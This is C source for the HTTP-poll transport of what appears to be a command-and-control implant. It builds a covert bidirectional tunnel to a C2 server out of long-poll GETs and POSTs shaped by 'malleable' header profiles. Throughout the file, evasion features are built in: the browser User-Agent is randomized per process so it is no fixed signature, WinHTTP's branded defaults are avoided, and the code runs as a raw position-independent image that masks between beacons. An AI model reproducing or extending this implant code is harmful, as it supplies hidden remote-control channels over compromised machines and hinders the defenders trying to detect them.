/*
 * http_poll.c — shared malleable HTTP-poll state machine.
 *
 * One virtual bidirectional stream is simulated over request/response HTTP:
 * init POST -> GET long-polls (reads) -> POSTs (writes) -> close POST. Routing
 * is still carried in MsgAuth, never in the URL, so the channel is just a byte
 * pipe and SecureConn does the framing.
 *
 * The selected transport (transport_<name>.c) supplies exactly one operation,
 * hp_http_perform(); this file owns the HTTP-poll protocol on top of it. That
 * lets a transport be a raw TCP client, a dynamically loaded libcurl, or any
 * other implementation without duplicating the state machine.
 */

#include "transport.h"

#include "http_poll.h"

#include "platform.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

/* kind: 0 = READ (GET), 1 = WRITE, 2 = INIT, 3 = CLOSE (POST). */
enum { HP_REQ_READ = 0, HP_REQ_WRITE = 1, HP_REQ_INIT = 2, HP_REQ_CLOSE = 3 };

typedef struct {
  char **lines;
  size_t count;
  size_t cap;
} hdr_list;

/* Per-stream state. Defined here because build_headers() needs it. */
typedef struct {
  char *url;
  c2_http_profile profile; /* strings borrowed from the agent config */
  char session[40];
  uint8_t *pending;
  size_t plen;
  size_t poff;
  const c2_agent_config *cfg; /* CA and DoH settings */
  /* Non-zero when a relay set a read deadline (see hp_set_timeout); the main
   * message tunnel leaves it at 0 and keeps the configured poll window. */
  long read_timeout_s;
  /* Spinlock over pending/plen/poff. A relay reads and writes the same stream
   * from two threads, and a lock keeps pthread out of the agent's host call
   * graph (a raw PIC image has no -pthread DT_NEEDED to resolve). */
  atomic_flag pending_lock;
} hp_ctx;

static void hp_lock(hp_ctx *h) {
  while (
      atomic_flag_test_and_set_explicit(&h->pending_lock, memory_order_acquire))
    ;
}

static void hp_unlock(hp_ctx *h) {
  atomic_flag_clear_explicit(&h->pending_lock, memory_order_release);
}

static void hdr_free(hdr_list *h) {
  for (size_t i = 0; i < h->count; i++)
    free(h->lines[i]);
  free(h->lines);
  h->lines = NULL;
  h->count = h->cap = 0;
}

static int hdr_push(hdr_list *h, char *line) {
  if (h->count == h->cap) {
    size_t cap = h->cap ? h->cap * 2 : 8;
    char **nl = (char **)realloc(h->lines, cap * sizeof(char *));
    if (nl == NULL)
      return -1;
    h->lines = nl;
    h->cap = cap;
  }
  h->lines[h->count++] = line;
  return 0;
}

/* Case-insensitive equality without <strings.h>, whose name would collide with
 * the project's freestanding strings.h on the include path. */
static int ci_eq(const char *a, const char *b) {
  while (*a && *b) {
    char x = *a++;
    char y = *b++;
    if (x >= 'A' && x <= 'Z')
      x = (char)(x + 32);
    if (y >= 'A' && y <= 'Z')
      y = (char)(y + 32);
    if (x != y)
      return 0;
  }
  return *a == '\0' && *b == '\0';
}

/* Case-insensitive header-name check on a built line ("Name: value"). */
static int hdr_has(const hdr_list *h, const char *name) {
  size_t n = strlen(name);
  for (size_t i = 0; i < h->count; i++) {
    const char *line = h->lines[i];
    size_t j = 0;
    for (; j < n && line[j]; j++) {
      char c = line[j];
      if (c >= 'A' && c <= 'Z')
        c = (char)(c + 32);
      if (c != name[j])
        break;
    }
    if (j == n && line[j] == ':')
      return 1;
  }
  return 0;
}

/* Fallback User-Agent for a profile that omits one. The browser major and
 * build numbers vary per process so the fallback is not one fixed signature. */
static void hp_default_ua(char *out, size_t cap) {
  uint32_t r = 0;
  if (c2_platform_random((uint8_t *)&r, sizeof(r)) != 0)
    r = (uint32_t)time(NULL);
  unsigned major = 118u + (r % 8u);
  unsigned build = 5000u + ((r >> 8) % 5000u);
  unsigned patch = 50u + ((r >> 16) % 150u);
#ifdef C2_PLATFORM_WINDOWS
  snprintf(out, cap,
           "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
           "(KHTML, like Gecko) Chrome/%u.0.%u.%u Safari/537.36",
           major, build, patch);
#else
  snprintf(out, cap,
           "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
           "(KHTML, like Gecko) Chrome/%u.0.%u.%u Safari/537.36",
           major, build, patch);
#endif
}

/* Expand "%s" in a malleable value with the session id. */
static void fmt_value(c2_str in, const char *session, char *out, size_t cap) {
  size_t o = 0;
  for (size_t i = 0; i < in.len && o + 1 < cap; i++) {
    if (in.ptr[i] == '%' && i + 1 < in.len && in.ptr[i + 1] == 's') {
      for (const char *s = session; *s && o + 1 < cap; s++)
        out[o++] = *s;
      i++;
    } else {
      out[o++] = in.ptr[i];
    }
  }
  out[o] = '\0';
}

/* Append one header, merging Cookie values with "; ". */
static int add_header(hdr_list *h, c2_str name, c2_str value,
                      const char *session, char *cookie, size_t cookie_cap) {
  if (name.len == 0 || name.ptr == NULL)
    return 0;
  char nbuf[64];
  if (name.len >= sizeof(nbuf))
    return 0;
  memcpy(nbuf, name.ptr, name.len);
  nbuf[name.len] = '\0';

  char vbuf[1024];
  fmt_value(value, session, vbuf, sizeof(vbuf));

  if (ci_eq(nbuf, "Cookie")) {
    size_t used = strlen(cookie);
    size_t add = strlen(vbuf);
    if (used + (used ? 2 : 0) + add + 1 < cookie_cap) {
      if (used) {
        memcpy(cookie + used, "; ", 2);
        used += 2;
      }
      memcpy(cookie + used, vbuf, add + 1);
    }
    return 0;
  }

  size_t nlen = strlen(nbuf), vlen = strlen(vbuf);
  char *line = (char *)malloc(nlen + 2 + vlen + 1);
  if (line == NULL)
    return -1;
  memcpy(line, nbuf, nlen);
  line[nlen] = ':';
  line[nlen + 1] = ' ';
  memcpy(line + nlen + 2, vbuf, vlen + 1);
  if (hdr_push(h, line) != 0) {
    free(line);
    return -1;
  }
  return 0;
}

/* Build the header list for one request. kind: 0 = GET, 1 = write POST,
 * 2 = init POST, 3 = close POST. */
static int build_headers(const hp_ctx *h, int kind, hdr_list *out) {
  char cookie[1024];
  cookie[0] = '\0';
  const c2_http_profile *p = &h->profile;
  for (size_t i = 0; i < p->header_count; i++)
    if (add_header(out, p->header_keys[i], p->header_values[i], h->session,
                   cookie, sizeof(cookie)) != 0)
      return -1;
  if (add_header(out, p->session_header, p->session_value, h->session, cookie,
                 sizeof(cookie)) != 0)
    return -1;
  if (kind == 2 && add_header(out, p->init_header, p->init_value, h->session,
                              cookie, sizeof(cookie)) != 0)
    return -1;
  if (kind == 3 && add_header(out, p->close_header, p->close_value, h->session,
                              cookie, sizeof(cookie)) != 0)
    return -1;
  /* A profile without a User-Agent would let WinHTTP send its own branded
   * default. The Go builder always supplies one; keep the fallback generic. */
  if (!hdr_has(out, "user-agent")) {
    char ua[160];
    hp_default_ua(ua, sizeof(ua));
    if (add_header(out, c2_str_lit("User-Agent"), c2_str_of(ua, strlen(ua)),
                   h->session, cookie, sizeof(cookie)) != 0)
      return -1;
  }
  if (cookie[0]) {
    size_t cl = strlen(cookie);
    char *line = (char *)malloc(cl + 8 + 1);
    if (line == NULL)
      return -1;
    memcpy(line, "Cookie: ", 8);
    memcpy(line + 8, cookie, cl + 1);
    if (hdr_push(out, line) != 0) {
      free(line);
      return -1;
    }
  }
  return 0;
}

/* ------------------------------------------------------------------------- */
/* Streaming state                                                             */
/* ------------------------------------------------------------------------- */

static int pending_append(hp_ctx *h, const uint8_t *data, size_t len) {
  if (len == 0)
    return 0;
  size_t avail = h->plen - h->poff;
  uint8_t *nb = (uint8_t *)realloc(h->pending, avail + len);
  if (nb == NULL)
    return -1;
  h->pending = nb;
  if (h->poff)
    memmove(h->pending, h->pending + h->poff, avail);
  memcpy(h->pending + avail, data, len);
  h->plen = avail + len;
  h->poff = 0;
  return 0;
}

/* User-configurable window for draining queued commands after hello. The
 * agent closes the tunnel and masks when it expires. */
static long hp_read_timeout_s(const c2_agent_config *cfg) {
  long timeout = cfg->poll_window;
  if (timeout <= 0)
    timeout = 5; /* C2_DEFAULT_POLL_WINDOW */
  if (timeout > 3600)
    timeout = 3600;
  return timeout;
}

static int hp_request(hp_ctx *h, int kind, const uint8_t *body, size_t body_len,
                      uint8_t *resp, size_t resp_cap, size_t *resp_len,
                      long *status) {
  *resp_len = 0;
  *status = 0;

  hdr_list headers = {0};
  if (build_headers(h, kind, &headers) != 0) {
    hdr_free(&headers);
    return -1;
  }

  hp_http_request req;
  memset(&req, 0, sizeof(req));
  req.url = h->url;
  req.method = (kind == HP_REQ_READ) ? "GET" : "POST";
  req.headers = (const char *const *)headers.lines;
  req.header_count = headers.count;
  req.body = body;
  req.body_len = body_len;
  req.resp = resp;
  req.resp_cap = resp_cap;
  req.resp_len = resp_len;
  req.status = status;
  req.timeout_s = (kind == HP_REQ_READ) ? hp_read_timeout_s(h->cfg) : 30;
  if (kind == HP_REQ_READ && h->read_timeout_s > 0)
    req.timeout_s = h->read_timeout_s;
  req.ca_pem = &h->cfg->ca_pem;
  req.doh_server = &h->cfg->doh_server;

  c2_status st = hp_http_perform(&req);
  hdr_free(&headers);
  return st == C2_OK ? 0 : -1;
}

/* ---- c2_stream ops ---- */

/* Milliseconds between two monotonic clock readings. */
static long long elapsed_ms(uint64_t from, uint64_t to) {
  return to >= from ? (long long)(to - from) : 0;
}

static long hp_read(void *ctx, uint8_t *buf, size_t cap) {
  hp_ctx *h = (hp_ctx *)ctx;
  uint8_t *resp = (uint8_t *)malloc(64u * 1024u);
  if (resp == NULL)
    return C2_ERR_NOMEM;
  for (;;) {
    hp_lock(h);
    if (h->poff < h->plen) {
      size_t n = h->plen - h->poff;
      if (n > cap)
        n = cap;
      memcpy(buf, h->pending + h->poff, n);
      h->poff += n;
      if (h->poff == h->plen)
        h->poff = h->plen = 0;
      hp_unlock(h);
      free(resp);
      return (long)n;
    }
    hp_unlock(h);

    size_t rlen = 0;
    long status = 0;
    int timed = h->read_timeout_s > 0;
    uint64_t started = timed ? c2_platform_monotonic_ms() : 0;
    if (hp_request(h, HP_REQ_READ, NULL, 0, resp, 64u * 1024u, &rlen,
                   &status) != 0) {
      if (!timed) {
        /* Read window expired or the network failed. Hand control back so the
         * agent can close the tunnel and mask; the next beacon reconnects. */
        free(resp);
        return C2_STREAM_IDLE;
      }
      /* A relay read has a deadline, so a fast failure is not a long-poll
       * timeout: the C2 refused or reset the stream and the relay must stop
       * instead of spinning on a dead connection. */
      uint64_t now = c2_platform_monotonic_ms();
      long long budget_ms = (long long)h->read_timeout_s * 1000;
      free(resp);
      return elapsed_ms(started, now) + 1000 < budget_ms ? C2_ERR_IO
                                                         : C2_STREAM_IDLE;
    }
    if (status == 404) {
      /* The server closed the stream (the Go channel wrapper treats 404 as a
       * clean end of stream). Signal EOF so a download finishes normally and
       * a dead message tunnel reconnects. */
      free(resp);
      return 0;
    }
    if (status != 200) {
      free(resp);
      return C2_ERR_IO;
    }
    if (rlen > 0) {
      hp_lock(h);
      int rc = pending_append(h, resp, rlen);
      hp_unlock(h);
      if (rc != 0) {
        free(resp);
        return C2_ERR_NOMEM;
      }
      continue;
    }
    /* Empty long-poll: hand control back so the agent can send a keepalive
     * (the C2 drops a silent tunnel after handshakeTimeout). */
    free(resp);
    return C2_STREAM_IDLE;
  }
}

static long hp_write(void *ctx, const uint8_t *buf, size_t len) {
  hp_ctx *h = (hp_ctx *)ctx;
  uint8_t *resp = (uint8_t *)malloc(64u * 1024u);
  if (resp == NULL)
    return C2_ERR_NOMEM;
  size_t rlen = 0;
  long status = 0;
  int rc =
      hp_request(h, HP_REQ_WRITE, buf, len, resp, 64u * 1024u, &rlen, &status);
  if (rc != 0 || status != 200) {
    free(resp);
    return C2_ERR_IO;
  }
  /* A write response may carry read-side data; queue it. */
  if (rlen > 0) {
    hp_lock(h);
    int queued = pending_append(h, resp, rlen);
    hp_unlock(h);
    if (queued != 0) {
      free(resp);
      return C2_ERR_NOMEM;
    }
  }
  free(resp);
  return (long)len;
}

/* Bound the long-poll window of a relay stream. The main message tunnel never
 * calls this, so it keeps using the configured poll window. */
static int hp_set_timeout(void *ctx, int seconds) {
  hp_ctx *h = (hp_ctx *)ctx;
  if (h == NULL)
    return -1;
  if (seconds < 1)
    seconds = 1;
  if (seconds > 3600)
    seconds = 3600;
  h->read_timeout_s = seconds;
  return 0;
}

static void hp_close(void *ctx) {
  hp_ctx *h = (hp_ctx *)ctx;
  if (h == NULL)
    return;
  uint8_t *resp = (uint8_t *)malloc(4096);
  if (resp != NULL) {
    size_t rlen = 0;
    long status = 0;
    (void)hp_request(h, HP_REQ_CLOSE, NULL, 0, resp, 4096, &rlen, &status);
    free(resp);
  }
  free(h->pending);
  free(h->url);
  free(h);
}

static const c2_stream_ops hp_ops = {hp_read, hp_write, hp_close,
                                     hp_set_timeout};

static c2_status hp_open(void *ctx, const char *url,
                         const c2_http_profile *profile, c2_stream *out) {
  if (url == NULL || profile == NULL || out == NULL)
    return C2_ERR_ARG;

  const c2_agent_config *cfg = (const c2_agent_config *)ctx;
  if (cfg == NULL)
    return C2_ERR_ARG;
  hp_ctx *h = (hp_ctx *)calloc(1, sizeof(*h));
  if (h == NULL)
    return C2_ERR_NOMEM;
  atomic_flag_clear(&h->pending_lock);
  h->cfg = cfg;
  size_t ulen = strlen(url);
  h->url = (char *)malloc(ulen + 1);
  if (h->url == NULL) {
    free(h);
    return C2_ERR_NOMEM;
  }
  memcpy(h->url, url, ulen + 1);
  h->profile = *profile;

  /* Session id is not secret, but it must be unique per stream: a fixed value
   * would collide with the check-in stream's server-side session and let one
   * stream's close tear down another. A failed CSPRNG is fatal; a weak id is
   * worse than a failed stream. */
  uint8_t rnd[16];
  if (c2_platform_random(rnd, sizeof(rnd)) != 0) {
    free(h->url);
    free(h);
    return C2_ERR_CRYPTO;
  }
  c2_hex_encode(rnd, sizeof(rnd), h->session);

  /* Init POST establishes the virtual stream. */
  uint8_t *resp = (uint8_t *)malloc(4096);
  if (resp == NULL) {
    free(h->url);
    free(h);
    return C2_ERR_NOMEM;
  }
  size_t rlen = 0;
  long status = 0;
  int rc = hp_request(h, HP_REQ_INIT, NULL, 0, resp, 4096, &rlen, &status);
  free(resp);
  if (rc != 0 || status != 200) {
    free(h->url);
    free(h);
    return C2_ERR_IO;
  }

  out->ops = &hp_ops;
  out->ctx = h;
  return C2_OK;
}

static const c2_transport_ops hp_transport_ops = {hp_open};

c2_transport c2_transport_create(const c2_agent_config *cfg) {
  c2_transport t;
  t.ops = &hp_transport_ops;
  t.ctx = (void *)cfg;
  return t;
}
